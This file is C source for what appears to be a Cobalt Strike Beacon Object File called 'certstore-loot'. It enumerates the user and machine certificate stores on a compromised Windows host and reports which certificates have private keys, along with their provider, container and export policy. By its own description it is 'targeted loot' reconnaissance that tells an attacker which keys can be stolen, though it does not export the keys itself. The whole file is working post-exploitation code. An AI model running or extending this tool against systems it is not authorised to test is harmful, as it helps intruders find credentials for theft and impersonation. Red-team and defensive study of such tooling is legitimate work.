/*
 * certstore-loot [user|machine|all] - enumerate local certificate stores
 * for certificates with private keys, report the key provider/container and
 * whether the private key is exportable.
 *
 * This is targeted loot assistance: it does not export or print key
 * material.  Only the provider, container and export policy are shown.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

static void thumbprint(PCCERT_CONTEXT c, char *out, int outsz)
{
    BYTE hash[32];
    DWORD hlen = sizeof(hash), i;
    bof_memzero(hash, sizeof(hash));
    out[0] = 0;
    if (CRYPT32$CertGetCertificateContextProperty(c, CERT_HASH_PROP_ID,
                                                  hash, &hlen)) {
        int n = (int)(hlen < 20 ? hlen : 20);
        for (i = 0; i < (DWORD)n; i++) bof_hex(hash[i], 2, out + i * 2);
        out[n * 2] = 0;
    } else {
        bof_strncpy(out, "-", outsz);
    }
}

static const char *keyspec_name(DWORD spec)
{
    if (spec == CERT_NCRYPT_KEY_SPEC) return "CNG";
    if (spec == AT_SIGNATURE) return "AT_SIGNATURE";
    if (spec == AT_KEYEXCHANGE) return "AT_KEYEXCHANGE";
    return "?";
}

static void capi_details(PCCERT_CONTEXT c, HCRYPTPROV prov, DWORD spec,
                         int exportable, unsigned long err)
{
    char prov_name[256], container[256];
    DWORD len = sizeof(prov_name);
    CRYPT_KEY_PROV_INFO *pi = NULL;
    DWORD pisize = 0;

    prov_name[0] = 0;
    container[0] = 0;

    if (prov) {
        if (!ADVAPI32$CryptGetProvParam(prov, PP_NAME, (BYTE *)prov_name,
                                        &len, 0))
            prov_name[0] = 0;
        prov_name[sizeof(prov_name) - 1] = 0;
    }

    if (CRYPT32$CertGetCertificateContextProperty(c,
            CERT_KEY_PROV_INFO_PROP_ID, NULL, &pisize) && pisize > 0) {
        pi = (CRYPT_KEY_PROV_INFO *)KERNEL32$VirtualAlloc(
            NULL, pisize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (pi && CRYPT32$CertGetCertificateContextProperty(c,
                CERT_KEY_PROV_INFO_PROP_ID, pi, &pisize)) {
            if (pi->pwszContainerName)
                bof_w2a(pi->pwszContainerName, container, sizeof(container));
            if (!prov_name[0] && pi->pwszProvName)
                bof_w2a(pi->pwszProvName, prov_name, sizeof(prov_name));
        }
    }

    BeaconPrintf(CALLBACK_OUTPUT,
                 "    key       : CAPI spec=%s provider=%s container=%s\n",
                 keyspec_name(spec),
                 prov_name[0] ? prov_name : "-",
                 container[0] ? container : "-");
    if (prov) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "    exportable: %s\n",
                     exportable ? "YES (CryptGetKeyParam CRYPT_EXPORT)"
                                : "no");
    } else {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "    accessible: no (private key acquisition failed, "
                     "error %lu)\n", err);
    }
    if (pi) KERNEL32$VirtualFree(pi, 0, MEM_RELEASE);
}

static void cng_details(NCRYPT_HANDLE key, int exportable, unsigned long err)
{
    DWORD policy = 0, written = 0;
    wchar_t wname[256];
    char name[256];
    SECURITY_STATUS ss;

    name[0] = 0;
    if (key) {
        ss = NCRYPT$NCryptGetProperty(key, NCRYPT_NAME_PROPERTY,
                                      (PBYTE)wname, sizeof(wname), &written, 0);
        if (ss == 0) {
            wname[(sizeof(wname) / sizeof(wchar_t)) - 1] = 0;
            bof_w2a(wname, name, sizeof(name));
        }
        NCRYPT$NCryptGetProperty(key, NCRYPT_EXPORT_POLICY_PROPERTY,
                                 (PBYTE)&policy, sizeof(policy), &written, 0);
    }

    BeaconPrintf(CALLBACK_OUTPUT,
                 "    key       : CNG name=%s export-policy=0x%lx\n",
                 name[0] ? name : "-", (unsigned long)policy);
    if (key) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "    exportable: %s\n", exportable ? "YES" : "no");
    } else {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "    accessible: no (NCrypt key acquisition failed, "
                     "error %lu)\n", err);
    }
}

static void inspect_cert(PCCERT_CONTEXT c)
{
    char subject[512], thumb[64], expires[32];
    SYSTEMTIME st;
    HCRYPTPROV_OR_NCRYPT_KEY_HANDLE key = 0;
    DWORD spec = 0;
    BOOL free_key = FALSE;
    int exportable = 0;
    unsigned long err = 0;

    CRYPT32$CertGetNameStringA(c, CERT_NAME_SIMPLE_DISPLAY_TYPE, 0, NULL,
                               subject, sizeof(subject));
    thumbprint(c, thumb, sizeof(thumb));
    bof_memzero(&st, sizeof(st));
    KERNEL32$FileTimeToSystemTime(&c->pCertInfo->NotAfter, &st);
    bof_snprintf(expires, sizeof(expires), "%04u-%02u-%02u",
                 st.wYear, st.wMonth, st.wDay);

    BeaconPrintf(CALLBACK_OUTPUT, "  Subject   : %s\n", subject);
    BeaconPrintf(CALLBACK_OUTPUT, "  SHA1      : %s\n", thumb);
    BeaconPrintf(CALLBACK_OUTPUT, "  Expires   : %s\n", expires);

    if (!CRYPT32$CryptAcquireCertificatePrivateKey(c,
            CRYPT_ACQUIRE_SILENT_FLAG, NULL, &key, &spec, &free_key)) {
        DWORD has = 0;
        err = KERNEL32$GetLastError();
        if (CRYPT32$CertGetCertificateContextProperty(c,
                CERT_KEY_PROV_INFO_PROP_ID, NULL, &has) ||
            CRYPT32$CertGetCertificateContextProperty(c,
                CERT_KEY_CONTEXT_PROP_ID, NULL, &has) ||
            CRYPT32$CertGetCertificateContextProperty(c,
                CERT_NCRYPT_KEY_HANDLE_PROP_ID, NULL, &has)) {
            BeaconPrintf(CALLBACK_OUTPUT,
                         "  Key       : present but not acquirable "
                         "(error %lu)\n", err);
        } else {
            BeaconPrintf(CALLBACK_OUTPUT,
                         "  Key       : no private key\n");
        }
        return;
    }

    if (spec == CERT_NCRYPT_KEY_SPEC) {
        DWORD policy = 0, written = 0;
        NCRYPT$NCryptGetProperty((NCRYPT_HANDLE)key,
                                 NCRYPT_EXPORT_POLICY_PROPERTY,
                                 (PBYTE)&policy, sizeof(policy), &written, 0);
        exportable = (policy & (NCRYPT_ALLOW_EXPORT_FLAG |
                                NCRYPT_ALLOW_PLAINTEXT_EXPORT_FLAG)) != 0;
        cng_details((NCRYPT_HANDLE)key, exportable, 0);
        if (free_key) NCRYPT$NCryptFreeObject((NCRYPT_HANDLE)key);
    } else {
        DWORD perms = 0, plen = sizeof(perms);
        HCRYPTKEY userkey = 0;
        if (ADVAPI32$CryptGetUserKey((HCRYPTPROV)key, spec, &userkey)) {
            if (ADVAPI32$CryptGetKeyParam(userkey, KP_PERMISSIONS,
                                          (BYTE *)&perms, &plen, 0))
                exportable = (perms & CRYPT_EXPORT) != 0;
            ADVAPI32$CryptDestroyKey(userkey);
        }
        capi_details(c, (HCRYPTPROV)key, spec, exportable, 0);
        if (free_key) ADVAPI32$CryptReleaseContext((HCRYPTPROV)key, 0);
    }
    BeaconPrintf(CALLBACK_OUTPUT, "  Result    : private key %s\n\n",
                 exportable ? "EXPORTABLE" : "present (not exportable)");
}

static int loot_store(DWORD location, const wchar_t *store_name,
                      const char *label)
{
    HCERTSTORE h;
    PCCERT_CONTEXT c = NULL;
    int count = 0;

    h = CRYPT32$CertOpenStore(CERT_STORE_PROV_SYSTEM_W, 0, 0,
                              location | CERT_STORE_READONLY_FLAG |
                              CERT_STORE_OPEN_EXISTING_FLAG,
                              store_name);
    if (!h) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "%s\\%ls: open failed: %lu\n", label, store_name,
                     (unsigned long)KERNEL32$GetLastError());
        return 0;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "\n%s\\%ls\n", label, store_name);
    while ((c = CRYPT32$CertEnumCertificatesInStore(h, c)) != NULL) {
        DWORD sz = 0;
        int has_key = 0;
        if (CRYPT32$CertGetCertificateContextProperty(c,
                CERT_KEY_PROV_INFO_PROP_ID, NULL, &sz) ||
            CRYPT32$CertGetCertificateContextProperty(c,
                CERT_KEY_CONTEXT_PROP_ID, NULL, &sz) ||
            CRYPT32$CertGetCertificateContextProperty(c,
                CERT_NCRYPT_KEY_HANDLE_PROP_ID, NULL, &sz)) {
            has_key = 1;
        }
        if (has_key) {
            count++;
            inspect_cert(c);
        }
    }
    CRYPT32$CertCloseStore(h, 0);

    if (!count)
        BeaconPrintf(CALLBACK_OUTPUT,
                     "  no certificates with private keys\n");
    return count;
}

void go(char *args, int alen)
{
    datap parser;
    char *which = NULL;
    int wlen = 0, total = 0;
    int user = 1, machine = 1;

    BeaconDataParse(&parser, args, alen);
    which = BeaconDataExtract(&parser, &wlen);
    if (which && which[0]) {
        if (bof_stricmp(which, "user") == 0) machine = 0;
        else if (bof_stricmp(which, "machine") == 0) user = 0;
        else if (bof_stricmp(which, "all") != 0) {
            BeaconPrintf(CALLBACK_ERROR,
                         "usage: certstore-loot [user|machine|all]\n");
            return;
        }
    }

    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] Certificates with private keys (targeted loot view)\n");
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] Key material is never exported or printed.\n");

    if (user) {
        total += loot_store(CERT_SYSTEM_STORE_CURRENT_USER, L"MY",
                            "CurrentUser");
        total += loot_store(CERT_SYSTEM_STORE_CURRENT_USER, L"CA",
                            "CurrentUser");
    }
    if (machine) {
        total += loot_store(CERT_SYSTEM_STORE_LOCAL_MACHINE, L"MY",
                            "LocalMachine");
        total += loot_store(CERT_SYSTEM_STORE_LOCAL_MACHINE, L"CA",
                            "LocalMachine");
    }

    BeaconPrintf(CALLBACK_OUTPUT,
                 "\n[*] Certificates with private keys: %d\n", total);
    if (!total)
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] No private-key certificates found in the scanned "
                     "stores.\n");
}
